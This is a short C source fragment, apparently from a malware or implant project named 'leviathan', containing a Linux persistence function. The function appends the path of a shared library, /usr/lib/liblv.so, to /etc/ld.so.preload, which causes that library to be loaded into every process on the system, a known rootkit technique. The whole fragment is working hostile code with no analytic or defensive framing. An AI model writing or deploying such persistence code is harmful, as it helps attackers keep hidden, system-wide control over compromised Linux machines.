#ifdef __linux__
#include "../include/leviathan.h"
void lv_persist_linux_ld_preload(void){int f=open("/etc/ld.so.preload",O_WRONLY|O_APPEND|O_CREAT,0644);if(f>=0){const char*s="/usr/lib/liblv.so\n";write(f,s,strlen(s));close(f);}}
#endif
